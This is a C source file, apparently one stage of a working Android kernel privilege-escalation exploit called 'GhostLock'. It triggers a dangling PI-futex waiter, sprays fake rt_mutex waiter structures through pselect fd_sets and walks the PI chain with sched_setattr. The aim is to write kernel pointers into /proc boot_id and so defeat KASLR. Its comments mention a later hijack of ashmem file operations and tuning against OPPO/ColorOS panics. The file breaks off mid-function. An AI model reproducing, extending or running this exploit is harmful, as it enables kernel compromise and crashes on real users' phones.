#include "common.h"

/* AUDIT R42: hard cap on TOTAL slide attempts (including clean retries). */
#define SLIDE_MAX_ATTEMPTS 12
#define SLIDE_MSG_MAGIC 0x53394C4944455234ULL /* "S9LIDER4" */
/*
 * AUDIT L-10 (round 30, 2026-12-27): every attempt that reaches pselect has
 * already overwritten the boot_id render slot with kernel pointer bytes (the
 * GhostLock write is the primitive, not a side effect), and the repair cannot
 * run until a later stage hijacks *ashmem_misc.fops. Repeating that damage
 * SLIDE_MAX_ATTEMPTS times buys nothing — a 115s budget fits ~3 full attempts
 * anyway — and every retry leaves the slot dirty for longer. Stop after this
 * many polluted attempts (bad result / unreapable child), not just at the
 * outer 20-attempt bound. Successful attempts and attempts that never reached
 * pselect (page-prep/pipe/fork failures) do not count.
 */
#define SLIDE_MAX_POLLUTED_ATTEMPTS 3
/*
 * AUDIT A-19 (round 25, 2026-12-12): iteration bounds for the inter-thread
 * handshakes, at the 200 us poll granularity used below.
 *
 * SLIDE_HANDSHAKE_TICKS (10 s) covers the fast handshakes: waiter_tid,
 * waiter_ready, owner_started. Those complete in microseconds on a healthy
 * run, so a peer that has not published its flag after 10 s has died.
 *
 * SLIDE_GO_TICKS is deliberately much larger. slide_consume_go is only set
 * inside slide_pselect_stack_copy(), which runs AFTER the waiter's
 * FUTEX_WAIT_REQUEUE_PI has returned — and that call carries a
 * SLIDE_WAIT_SECONDS (30 s) timeout on the miss path. So on a perfectly
 * healthy run the consumer can legitimately wait ~30 s for the go signal;
 * bounding that at 10 s aborted the consumer mid-attempt (observed on device
 * 2026-12-12: "consume_begin/go never set (~10s)" while the waiter was still
 * progressing normally). Give it the full requeue window plus margin.
 */
#define SLIDE_HANDSHAKE_TICKS 50000
#define SLIDE_GO_TICKS (SLIDE_WAIT_SECONDS * 5000 + 50000)
#define SLIDE_CONSUME_DELAY 2000
#define SLIDE_CONSUME_USEC 0
#define SLIDE_PSELECT_NFDS PSELECT_ROUTE_NFDS
#define SLIDE_PSELECT_PAD_BYTES 0
#define SLIDE_PSELECT_WORD_SHIFT 0
#define SLIDE_WAIT_SECONDS 30

#define SLIDE_PSELECT_TIMEOUT_SEC 1
#define SLIDE_CONSUMER_CALLS 1

static uint32_t slide_f_wait;
static uint32_t slide_f_pi_target;
static uint32_t slide_f_pi_chain;
static atomic_int slide_waiter_ready;
static atomic_int slide_waiter_waiting;
static atomic_int slide_owner_started;
static atomic_int slide_route_done;
static atomic_int slide_waiter_tid;
static atomic_int slide_consume_calls;
static atomic_int slide_consume_go;
static atomic_int slide_consume_seen;
static atomic_int slide_consume_lost;
static atomic_int slide_consume_enter_sched;
static atomic_int slide_consume_stop;
static atomic_int slide_consume_sched_ok;
static atomic_int slide_consume_last_sched_ret;
static atomic_int slide_consume_last_sched_errno;
/* Nebula GhostLock signal: owner signals EDEADLK via this flag. */
/* Waiter polls this after FUTEX_WAIT_REQUEUE_PI returns. */
static atomic_int slide_deadlock_seen;
/* Signal for waiter -> consumer: consume phase may begin. */
static atomic_int slide_consume_begin;
// AUDIT R42: pselect reached / fd-bind state and child report fd.
static atomic_int slide_reached_pselect;
static int slide_open_fds_failed;
static int slide_child_pipe_fd = -1;

// AUDIT R42: fixed-size child->parent report written on every child exit path.
struct slide_msg {
  uint64_t magic;
  int reached_pselect;
  int consume_calls;
  int bootid_state;
  unsigned long long stext;
  unsigned long long leaked_ptr;
};

/* Immediate boot_id capture: read right after pselect returns, before
 * the delayed kernel panic from nfulnl_logger corruption kills us. */
static char slide_immediate_bootid[80];
static int slide_immediate_bootid_len;

/* TRUE pre-leak boot_id snapshot (run187 lesson: slide-only pollution kills
 * every newly-forked app on ColorOS; the repair must write this back). */
char slide_true_bootid[80];
int slide_true_bootid_len;

/* AUDIT A-10 (round 24, 2026-12-12): how many slide attempts got far enough to
 * land the GhostLock store. Each one leaves the boot_id render slot pointing at
 * the nfnetlink loggers array, so this count is literally "how many times we
 * dirtied /proc/sys/kernel/random/boot_id". Non-zero means the process must not
 * exit without the downstream repair running. */
int slide_polluted_attempts;

static void slide_stage(const char *name) {
  dprintf(STDERR_FILENO, "SLIDE_STAGE:%s\n", name);
  fsync(STDERR_FILENO);
}

static void slide_unlock_pi(const char *name, uint32_t *futex) {
  errno = 0;
  if (futex_op(futex, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("slide unlock %s failed errno=%d\n", name, errno);
  }
}

// AUDIT R42: read current /proc boot_id (newline stripped) into buf.
static int slide_read_bootid_now(char *buf, size_t buflen) {
  if (buflen == 0) {
    return 0;
  }
  memset(buf, 0, buflen);
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  ssize_t n = read(fd, buf, buflen - 1);
  close(fd);
  if (n <= 0) {
    return 0;
  }
  buf[n] = '\0';
  buf[strcspn(buf, "\r\n")] = '\0';
  return (int)strlen(buf);
}

// AUDIT R42: 1 only when current boot_id is positively verified identical to
// the pre-slide original UUID.
static int slide_bootid_is_original(void) {
  char cur[80];
  if (slide_true_bootid_len <= 0) {
    return 0;
  }
  int n = slide_read_bootid_now(cur, sizeof(cur));
  if (n <= 0) {
    return 0;
  }
  size_t tlen = strcspn(slide_true_bootid, "\r\n");
  if (tlen < 36) {
    return 0;
  }
  return (size_t)n == tlen && memcmp(cur, slide_true_bootid, tlen) == 0;
}

// AUDIT R42: bootid_state 0 = unchanged original UUID; 1 = expected kernel
// pointer shape; 2 = abnormal/unexpected dirty bytes (or unreadable after
// pselect was entered).
static int slide_classify_bootid_state(void) {
  char buf[80];
  int n = slide_read_bootid_now(buf, sizeof(buf));
  if (n <= 0 && slide_immediate_bootid_len > 0) {
    size_t copy = (size_t)slide_immediate_bootid_len;
    if (copy >= sizeof(buf)) {
      copy = sizeof(buf) - 1;
    }
    memcpy(buf, slide_immediate_bootid, copy);
    buf[copy] = '\0';
    buf[strcspn(buf, "\r\n")] = '\0';
    n = (int)strlen(buf);
  }
  if (n <= 0) {
    return atomic_load(&slide_reached_pselect) ? 2 : 0;
  }
  if (slide_true_bootid_len > 0) {
    size_t tlen = strcspn(slide_true_bootid, "\r\n");
    if (tlen >= 36 && (size_t)n == tlen &&
        memcmp(buf, slide_true_bootid, tlen) == 0) {
      return 0;
    }
  }
  unsigned char raw[16];
  int nibble = -1;
  int out = 0;
  for (int i = 0; i < n && out < 16; i++) {
    int v = hex_value(buf[i]);
    if (v < 0) {
      continue;
    }
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    raw[out++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  if (out == 16) {
    uint64_t leaked = 0;
    for (int i = 0; i < 8; i++) {
      leaked |= (uint64_t)raw[i] << (i * 8);
    }
    leaked &= ~(uint64_t)3;
    if ((leaked >> 48) == 0xffff) {
      return 1;
    }
  }
  return 2;
}

// AUDIT R42: non-fatal write loop (never SYSCHK/exit) followed by _exit.
static void __attribute__((noreturn)) slide_child_finish_exit(
    int fd, uint64_t stext, int exit_code) {
  struct slide_msg msg;
  memset(&msg, 0, sizeof(msg));
  msg.magic = SLIDE_MSG_MAGIC;
  msg.reached_pselect = atomic_load(&slide_reached_pselect);
  msg.consume_calls = atomic_load(&slide_consume_calls);
  msg.bootid_state = slide_classify_bootid_state();
  msg.stext = (unsigned long long)stext;
  msg.leaked_ptr = (unsigned long long)boot_id_leaked_ptr;

  if (fd >= 0) {
    const unsigned char *p = (const unsigned char *)&msg;
    size_t left = sizeof(msg);
    while (left > 0) {
      ssize_t w = write(fd, p, left);
      if (w < 0 && errno == EINTR) {
        continue;
      }
      if (w <= 0) {
        break;
      }
      p += w;
      left -= (size_t)w;
    }
  }
  _exit(exit_code);
}

int slide_pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (SLIDE_PSELECT_NFDS + bits_per_word - 1) / bits_per_word;
}

int slide_pselect_global_word(int waiter_word) {
  return SLIDE_PSELECT_WORD_SHIFT + waiter_word;
}

int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }
  /* AUDIT 2026-12-05: guard the division below. */
  if (words_per_set <= 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = slide_pselect_global_word(waiter_word);
  int placed = slide_pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    /*
     * AUDIT R42: never pr_error()/exit() inside the dirty window. Callers fail
     * before pselect via slide_open_fds_failed/slide_pselect_stack_copy checks.
     */
    pr_warning("slide pselect cannot place %s waiter_word=%d global_word=%d "
             "words_per_set=%d nfds=%d (NFDS too small for the waiter layout)\n",
             name, waiter_word, global_word, words_per_set,
             SLIDE_PSELECT_NFDS);
  }
}

void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  int words_per_set = slide_pselect_words_per_set();
  /*
   * a.so mode=1 defaults: parent=loggers(+0x140), left=bootid_data(+0x148).
   * Env: GHOSTLOCK_SLIDE_PARENT=nfulnl|loggers
   *      GHOSTLOCK_SLIDE_BOOTID=sysctl|data
   */
  uint64_t slide_parent = SLIDE_LOGGERS_0_1;
  uint64_t slide_left = SLIDE_BOOTID_DATA;
  {
    char *sp = getenv("GHOSTLOCK_SLIDE_PARENT");
    if (sp && (sp[0] == 'n' || sp[0] == 'N')) {
      slide_parent = SLIDE_NFULNL_LOGGER;
    } else if (sp && (sp[0] == 'l' || sp[0] == 'L')) {
      slide_parent = SLIDE_LOGGERS_0_1;
    }
    char *sb = getenv("GHOSTLOCK_SLIDE_BOOTID");
    if (sb && (sb[0] == 's' || sb[0] == 'S')) {
      slide_left = SLIDE_RANDOM_BOOT_ID_DATA;
    } else if (sb && (sb[0] == 'd' || sb[0] == 'D')) {
      slide_left = SLIDE_BOOTID_DATA;
    }
    pr_info("slide stack topo: parent=%s p0=%016llx left=%s p0=%016llx\n",
            (slide_parent == SLIDE_NFULNL_LOGGER) ? "nfulnl" : "loggers",
            (unsigned long long)slide_parent,
            (slide_left == SLIDE_BOOTID_DATA) ? "bootid_data" : "sysctl_bootid",
            (unsigned long long)slide_left);
  }
  slide_topo_parent = slide_parent;
  slide_topo_left = slide_left;
  struct slide_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  } words[] = {
    /*
     * GhostLock: *left = parent|color → boot_id buffer becomes parent ptr.
     */
    {0, slide_parent, "tree_pc"},
    {1, 0, "tree_right"},
    {2, slide_left, "tree_left"},
    {3, FAKE_WAITER_PRIO, "tree_prio"},
    {4, 0, "tree_deadline"},
    {5, slide_parent, "pi0"},
    {6, 0, "pi1"},
    {7, slide_left, "pi2"},
    {8, FAKE_WAITER_PRIO, "pi_prio"},
    {9, 0, "pi_deadline"},
    /*
     * Do NOT use SLIDE_INIT_TASK as waiter->task (OPPO wake path panic).
     * Use sprayed fake_task.
     */
    {10, fake_task, "task"},
    {11, fake_lock, "lock"},
    {12, 3, "wake_state"},
    {13, 0, "ww_ctx"},
  };
  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct slide_waiter_word *w = &words[i];
    slide_pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->value, w->name);
  }
}

void open_slide_selected_fds(fd_set *in, fd_set *out, fd_set *ex, int read_fd) {
  /* AUDIT R42: common.h declares this void; record any dup2 failure in
   * slide_open_fds_failed and bail out BEFORE pselect via caller. */
  slide_open_fds_failed = 0;
  for (int fd = 0; fd < SLIDE_PSELECT_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      if (dup2(read_fd, fd) < 0) {
        slide_open_fds_failed = errno ? errno : EIO;
        pr_warning("slide dup2(%d -> %d) failed errno=%d before pselect\n",
                   read_fd, fd, slide_open_fds_failed);
        return;
      }
    }
  }
  if (dup2(read_fd, SLIDE_PSELECT_NFDS - 1) < 0) {
    slide_open_fds_failed = errno ? errno : EIO;
    pr_warning("slide dup2(%d -> %d) failed errno=%d before pselect\n",
               read_fd, SLIDE_PSELECT_NFDS - 1, slide_open_fds_failed);
    return;
  }
  FD_SET(SLIDE_PSELECT_NFDS - 1, ex);
}

/*
 * AUDIT A-20 (round 25, 2026-12-12): returns int (0 = ok, -1 = could not build
 * the fd-set/pipe scaffolding) instead of exiting.
 *
 * This runs in the waiter thread of the forked slide child. `pr_error` here
 * used to kill the child from inside a thread that has already participated in
 * the PI-lock choreography, so the child died without writing its 24-byte
 * result and the parent could only conclude "attempt failed" after its 60 s
 * select timeout — while boot_id had potentially already been dirtied.
 * Returning -1 lets the child unwind deliberately and report.
 */
int slide_pselect_stack_copy(void) {
  if (!page_base || !fake_lock || !fake_w0) {
    pr_warning("slide pselect missing kernel page base=%016zx lock=%016zx "
               "w0=%016zx — cannot arm pselect\n",
               page_base, fake_lock, fake_w0);
    fsync(STDERR_FILENO);
    return -1;
  }

  int pipefd[2] = {-1, -1};
  if (pipe(pipefd) != 0) {
    pr_warning("slide pselect pipe failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    return -1;
  }
  int block_fd = (int)syscall(SYS_timerfd_create, CLOCK_MONOTONIC, 0);
  if (block_fd < 0) {
    pr_warning("slide timerfd_create failed errno=%d; using pipe read end\n",
               errno);
    block_fd = pipefd[0];
  }
  int high_read = fcntl(block_fd, F_DUPFD, SLIDE_PSELECT_NFDS + 16);
  if (high_read < 0) {
    pr_warning("slide pselect F_DUPFD read errno=%d — cannot arm pselect\n",
               errno);
    fsync(STDERR_FILENO);
    if (block_fd != pipefd[0]) {
      close(block_fd);
    }
    close(pipefd[0]);
    close(pipefd[1]);
    return -1;
  }

  fd_set in;
  fd_set out;
  fd_set ex;
  prepare_slide_pselect_fdsets(&in, &out, &ex);
  open_slide_selected_fds(&in, &out, &ex, high_read);
  if (slide_open_fds_failed) {
    pr_warning("slide pselect: fd binding failed errno=%d — returning -1 "
               "before pselect\n", slide_open_fds_failed);
    close(high_read);
    if (block_fd != pipefd[0]) {
      close(block_fd);
    }
    close(pipefd[0]);
    close(pipefd[1]);
    return -1;
  }

  atomic_store(&slide_consume_stop, 0);
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_consume_seen, 0);
  atomic_store(&slide_consume_lost, 0);
  atomic_store(&slide_consume_enter_sched, 0);
  atomic_store(&slide_consume_calls, 0);
  atomic_store(&slide_consume_sched_ok, 0);
  atomic_store(&slide_consume_last_sched_ret, -1);
  atomic_store(&slide_consume_last_sched_errno, 0);

  struct timespec timeout = {
    .tv_sec = SLIDE_PSELECT_TIMEOUT_SEC,
    .tv_nsec = 0,
  };
  struct timespec *timeoutp = &timeout;

  pr_info("slide pselect diag page_base=%016zx fake_lock=%016zx fake_w0=%016zx fake_task=%016zx fake_right=%016zx\n",
          page_base, fake_lock, fake_w0, fake_task, fake_right);
  pr_info("slide pselect addrs nfulnl=%016zx bootid=%016zx init_task=%016zx "
          "(p0_data_alias; NOT data_addr/page_base)\n",
          SLIDE_NFULNL_LOGGER, SLIDE_RANDOM_BOOT_ID_DATA, SLIDE_INIT_TASK);
  slide_stage("PSELECT_READY");
  atomic_store(&slide_consume_go, 1);
  errno = 0;
  slide_stage("PSELECT_CALL");
  // AUDIT R42: from here on the kernel render slot may be dirtied.
  atomic_store(&slide_reached_pselect, 1);

  int ret = pselect(SLIDE_PSELECT_NFDS, &in, &out, &ex, timeoutp, NULL);
  int saved_errno = errno;

  /* Issue #3: capture boot_id IMMEDIATELY after pselect returns.
   * rb_erase may have written nfulnl_logger into the boot_id buffer;
   * nfulnl_logger itself is also corrupted, so panic can race us. */
  {
    int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (bfd >= 0) {
      slide_immediate_bootid_len = (int)read(bfd, slide_immediate_bootid,
                                             sizeof(slide_immediate_bootid) - 1);
      close(bfd);
      if (slide_immediate_bootid_len > 0) {
        slide_immediate_bootid[slide_immediate_bootid_len] = '\0';
        pr_info("slide IMMEDIATE boot_id pid=%d len=%d value=[%s]\n",
                   getpid(), slide_immediate_bootid_len,
                   slide_immediate_bootid);
        fsync(STDERR_FILENO);
      } else {
        pr_warning("slide IMMEDIATE boot_id read returned %d errno=%d\n",
                   slide_immediate_bootid_len, errno);
      }
    } else {
      slide_immediate_bootid_len = -1;
      pr_warning("slide IMMEDIATE boot_id open failed errno=%d\n", errno);
    }
  }

  slide_stage("PSELECT_RETURN");
  atomic_store(&slide_consume_go, 0);
  pr_info("slide pselect returned ret=%d errno=%d calls=%d sched_ok=%d "
          "last_sched_ret=%d last_sched_errno=%d\n",
          ret, saved_errno, atomic_load(&slide_consume_calls),
          atomic_load(&slide_consume_sched_ok),
          atomic_load(&slide_consume_last_sched_ret),
          atomic_load(&slide_consume_last_sched_errno));

  close(high_read);
  if (block_fd != pipefd[0]) {
    close(block_fd);
  }
  close(pipefd[0]);
  close(pipefd[1]);
  // AUDIT R42: return actual pselect result (-1 on error, >=0 on completion).
  return ret;
}

void *slide_consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  // AUDIT R42: non-fatal pin (pin_to_core wraps SYSCHK/exit).
  pin_to_core_soft(CONSUMER_CORE);

  /*
   * AUDIT D-3 (round 5, 2026-12-12): both waits below used
   * `__asm__ volatile("yield")`. On arm64 YIELD is a scheduling HINT, not a
   * deschedule — and this thread is pinned to CONSUMER_CORE, so it spun that
   * core at 100% from thread creation until the requeue finally landed
   * (SLIDE_WAIT_SECONDS=30s timeout, up to SLIDE_MAX_ATTEMPTS=20 rounds).
   * If the waiter never published a tid, the first loop never ended at all.
   *
   * The a.so timing that matters is the usleep(50000) AFTER the go signal,
   * so 200us of poll granularity here cannot perturb the PI-walk timing.
   * A bounded iteration count is deliberately NOT used: the previous
   * behaviour was "wait forever", and turning a hang into a silent
   * mis-timed sched_setattr() would be worse than sleeping.
   */
  /*
   * AUDIT A-19 (round 25, 2026-12-12): bound these two handshakes.
   *
   * The D-3 note above says a bounded count was deliberately not used, because
   * turning a hang into a *mis-timed* sched_setattr() would be worse than
   * spinning. That reasoning holds for the sched_setattr timing, and it is
   * preserved: the usleep(50000) window below is untouched. What it did not
   * account for is the failure mode where the peer thread has DIED (it can —
   * slide_waiter_thread/ slide_owner_thread still contain pr_error() paths),
   * in which case no amount of waiting can ever satisfy the condition and the
   * child wedges until the parent's 60 s select timeout reaps it.
   *
   * So: wait generously (10 s = far longer than any successful handshake takes)
   * and only then give up. A healthy run never reaches the timeout, so the
   * timing that D-3 protects is unaffected; a dead-peer run now fails the
   * attempt quickly instead of burning 60 s.
   */
  int tid = 0;
  for (int i = 0; i < SLIDE_HANDSHAKE_TICKS; i++) {
    tid = atomic_load(&slide_waiter_tid);
    if (tid) {
      break;
    }
    usleep(200);
  }
  if (!tid) {
    pr_warning("slide consumer: waiter tid never published (~%ds) — "
               "abandoning this attempt\n", SLIDE_HANDSHAKE_TICKS / 5000);
    fsync(STDERR_FILENO);
    return NULL;
  }

  int go_ok = 0;
  for (int i = 0; i < SLIDE_GO_TICKS; i++) {
    // AUDIT R42: stop waiting promptly if route already aborted/completed.
    if (atomic_load(&slide_route_done) || atomic_load(&slide_consume_stop)) {
      return NULL;
    }
    if (atomic_load(&slide_consume_begin) &&
        atomic_load(&slide_consume_go)) {
      go_ok = 1;
      break;
    }
    usleep(200);
  }
  if (!go_ok) {
    pr_warning("slide consumer: consume_begin/go never set (~%ds) — "
               "abandoning this attempt\n", SLIDE_GO_TICKS / 5000);
    fsync(STDERR_FILENO);
    return NULL;
  }

  /* a.so slide_consumer_thread: after go==1, usleep(50000) then ONE
   * sched_setattr_tid; then set stop. Match that timing (env override OK). */
  {
    char *d = getenv("SLIDE_CONSUME_USLEEP");
    useconds_t us = d ? (useconds_t)strtoul(d, NULL, 0) : 50000;
    if (us > 0) {
      usleep(us);
    }
  }

  // AUDIT R42: re-check consume_go and route_done after the 50ms delay.
  if (!atomic_load(&slide_consume_go) || atomic_load(&slide_route_done)) {
    pr_warning("slide consumer: go cleared or route_done set after delay — "
               "skipping sched_setattr\n");
    atomic_store(&slide_consume_stop, 1);
    return NULL;
  }

  /* Single PI walk while fd_sets occupy the freed waiter stack frame. */
  {
    /* a.so: nice = (calls % 19) + 1 */
    int nice_val = (atomic_load(&slide_consume_calls) % 19) + 1;
    errno = 0;
    atomic_store(&slide_consume_enter_sched, 1);
    slide_stage("CONSUMER_CALL");
    long ret = sched_setattr_tid(tid, nice_val);
    int saved_errno = errno;
    slide_stage("CONSUMER_RETURN");
    atomic_store(&slide_consume_last_sched_ret, (int)ret);
    atomic_store(&slide_consume_last_sched_errno, saved_errno);
    if (ret == 0) {
      atomic_store(&slide_consume_sched_ok, 1);
    }
    atomic_store(&slide_consume_calls, 1);
    pr_info("slide consumer sched_setattr tid=%d iter=0 ret=%ld errno=%d\n",
            tid, ret, saved_errno);
    atomic_store(&slide_consume_stop, 1);
  }

  pr_info("slide consumer done\n");
  return NULL;
}

void *slide_waiter_thread(void *arg __attribute__((unused))) {
  // AUDIT R42: remove SYSCHK (exit path) inside child threads.
  int tid = (int)syscall(SYS_gettid);
  if (tid <= 0) {
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    return NULL;
  }
  atomic_store(&slide_waiter_tid, tid);

  if (futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("slide waiter lock chain errno=%d\n", errno);
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    return NULL;
  }

  atomic_store(&slide_waiter_ready, 1);
  /*
   * AUDIT A-19: bounded. waiter and owner wait on each other's flags, so if the
   * owner thread died before publishing (its FUTEX_LOCK_PI pr_error path above),
   * this loop could never terminate and the whole attempt would wedge until the
   * parent's 60 s timeout. A healthy handshake completes in microseconds.
   */
  {
    int ok = 0;
    for (int i = 0; i < SLIDE_HANDSHAKE_TICKS; i++) {
      if (atomic_load(&slide_owner_started)) {
        ok = 1;
        break;
      }
      usleep(200);
    }
    if (!ok) {
      pr_warning("slide waiter: owner never started (~%ds) — abandoning "
                 "attempt\n", SLIDE_HANDSHAKE_TICKS / 5000);
      fsync(STDERR_FILENO);
      atomic_store(&slide_consume_stop, 1);
      atomic_store(&slide_route_done, 1);
      return NULL;
    }
  }

  struct timespec timeout;
  memset(&timeout, 0, sizeof(timeout));
  if (clock_gettime(CLOCK_MONOTONIC, &timeout) != 0) {
    timeout.tv_sec = 0;
    timeout.tv_nsec = 0;
  }
  timeout.tv_sec += SLIDE_WAIT_SECONDS;

  atomic_store(&slide_waiter_waiting, 1);
  /* FUTEX_WAIT_REQUEUE_PI may return due to:
   * (a) normal wakeup (requeued to pi_target, we have the lock)
   * (b) error (EDEADLK -> pi_blocked_on dangling, the bug trigger)
   * We no longer check errno or return value. We just proceed.
   */
  futex_op(&slide_f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
           &slide_f_pi_target, 0);
  futex_op(&slide_f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);

  // AUDIT R42: brief bounded grace (<=50ms) for owner thread to publish
  // deadlock_seen right after our chain unlock wakes it. Still strictly refuse
  // pselect/consume_begin if slide_deadlock_seen remains unset.
  for (int i = 0; i < 250 && !atomic_load(&slide_deadlock_seen); i++) {
    usleep(200);
  }
  // AUDIT R42: a normal wakeup / spurious futex return without the GhostLock
  // EDEADLK must NEVER touch pselect or consume_begin. Publish route_done so
  // child main and consumer both exit cleanly.
  if (!atomic_load(&slide_deadlock_seen)) {
    pr_warning("slide waiter: futex returned without slide_deadlock_seen — "
               "aborting before pselect\n");
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    return NULL;
  }

  /* If owner set deadlock_seen, we triggered GhostLock's pi_blocked_on
   * dangling pointer. Waiter must continue to pselect ASAP before the
   * kernel reuses the freed waiter stack frame. */
  pr_info("slide waiter deadlock observed, entering pselect stage\n");

  /* Signal consumer to begin the sched_setattr PI-chain walk. */
  atomic_store(&slide_consume_begin, 1);

  /*
   * AUDIT A-20: on failure, still publish route_done so the consumer is not
   * left waiting forever, then unwind this thread normally. The child will
   * report a failed attempt; the parent counts it and retries.
   */
  int ps_ret = slide_pselect_stack_copy();
  atomic_store(&slide_route_done, 1);

  if (ps_ret < 0) {
    pr_warning("slide waiter: pselect arming/call failed ret=%d — attempt "
               "will report result\n", ps_ret);
    fsync(STDERR_FILENO);
    return NULL;
  }

  for (;;) {
    /*
     * AUDIT D-3 (round 5, 2026-12-12): was sleep(1). Same class as D-5
     * below: this thread lives as long as the forked slide child does, and
     * its only observer (slide_route_done, set above) has already been
     * signalled. Nothing needs a 1 Hz wakeup here.
     */
    sleep(30);
  }
}

void *slide_owner_thread(void *arg __attribute__((unused))) {
  if (futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("slide owner lock target errno=%d\n", errno);
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    return NULL;
  }

  /*
   * AUDIT A-19: bounded, same reasoning as the mirror-image wait in
   * slide_waiter_thread — the two threads wait on each other's flags.
   */
  {
    int ok = 0;
    for (int i = 0; i < SLIDE_HANDSHAKE_TICKS; i++) {
      if (atomic_load(&slide_waiter_ready)) {
        ok = 1;
        break;
      }
      usleep(200);
    }
    if (!ok) {
      pr_warning("slide owner: waiter never became ready (~%ds) — "
                 "abandoning attempt\n", SLIDE_HANDSHAKE_TICKS / 5000);
      fsync(STDERR_FILENO);
      slide_unlock_pi("pi_target", &slide_f_pi_target);
      atomic_store(&slide_consume_stop, 1);
      atomic_store(&slide_route_done, 1);
      return NULL;
    }
  }

  atomic_store(&slide_owner_started, 1);
  if (futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_warning("slide owner lock chain failed errno=%d\n", errno);
    slide_unlock_pi("pi_target", &slide_f_pi_target);
    // AUDIT R42: let child main wake and report rather than parking.
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    return NULL;
  }

  /* Deadlock is now guaranteed. Signal to waiter that GhostLock is triggered. */
  atomic_store(&slide_deadlock_seen, 1);

  /* Signal consumer: waiter is ready for PI chain walk. */
  /* Consumer should call sched_setattr(waiter_tid) to walk PI chain. */
  for (;;) {
    /*
     * AUDIT D-5 (round 5, 2026-12-12): was sleep(1). This thread is one of
     * three created per slide attempt (SLIDE_MAX_ATTEMPTS=20, each in a
     * forked child), and it never exits — it parks here while still HOLDING
     * slide_f_pi_chain. sleep(1) is a 1 Hz timer wakeup for as long as the
     * child lives. Raise it to 30s: the only observer was the deadlock flag
     * set above, and nothing waits on this thread again.
     */
    sleep(30);
  }
}

int hex_value(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

uint64_t slide_read_stext(void) {
  char buf[80];
  unsigned char raw[16];
  ssize_t n;

  /* Prefer the immediate capture from right after pselect (issue #3). */
  if (slide_immediate_bootid_len > 0) {
    memcpy(buf, slide_immediate_bootid, (size_t)slide_immediate_bootid_len);
    n = slide_immediate_bootid_len;
    pr_info("slide using immediate boot_id capture len=%zd\n", n);
  } else {
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
      pr_warning("slide boot_id read denied errno=%d\n", errno);
      return 0;
    }
    n = read(fd, buf, sizeof(buf) - 1);
    int saved_errno = errno;
    close(fd);
    if (n < 0) {
      pr_warning("slide boot_id read failed errno=%d\n", saved_errno);
      return 0;
    }
  }
  buf[n] = '\0';
  buf[strcspn(buf, "\r\n")] = '\0';
  pr_info("slide raw boot_id pid=%d len=%zd value=[%s]\n", getpid(), n, buf);
  /* Fact dump: first 16 bytes as hex (no interpretation). */
  {
    char hex[64];
    int hp = 0;
    for (int i = 0; i < 16 && i < (int)n && hp < (int)sizeof(hex) - 3; i++) {
      hp += snprintf(hex + hp, sizeof(hex) - (size_t)hp, "%02x",
                     (unsigned char)buf[i]);
    }
    pr_info("slide raw boot_id hex16=%s expected_p0_nfulnl=%016zx "
            "expected_p0_bootid=%016zx PHYS_LOAD=%llx\n",
            hex, (size_t)(p0_data_alias(SLIDE_NFULNL_LOGGER_IMAGE) & ~(uint64_t)3),
            (size_t)p0_data_alias(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE),
            (unsigned long long)P0_KERNEL_PHYS_LOAD);
  }

  int nibble = -1;
  int out = 0;
  for (ssize_t i = 0; i < n && out < 16; i++) {
    int v = hex_value(buf[i]);
    if (v < 0) {
      continue;
    }
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    raw[out++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  if (out != 16) {
    // AUDIT R42: non-UUID bytes mean the slot was overwritten with binary data.
    pr_warning("slide bad boot_id hex parse out=%d n=%zd "
               "(boot_id POLLUTED or binary corrupted, not a clean UUID)\n",
               out, n);
    return 0;
  }

  uint64_t leaked = 0;
